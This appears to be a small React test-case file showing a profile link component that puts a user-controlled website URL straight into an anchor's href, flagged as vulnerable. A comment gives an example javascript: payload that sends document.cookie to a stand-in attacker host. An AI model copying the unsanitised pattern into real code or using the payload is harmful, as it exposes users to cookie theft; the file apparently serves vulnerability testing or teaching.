import React from "react";

// Test case: a "share link" component driven by a user-editable profile field.
function ProfileLink({ user }) {
  // VULNERABLE: user.websiteUrl is attacker-controlled; if it's set to
  // "javascript:fetch('//evil.com/steal?c='+document.cookie)" it executes on click.
  return (
    <a href={user.websiteUrl} className="profile-link">
      Visit {user.name}'s website
    </a>
  );
}

export default ProfileLink;
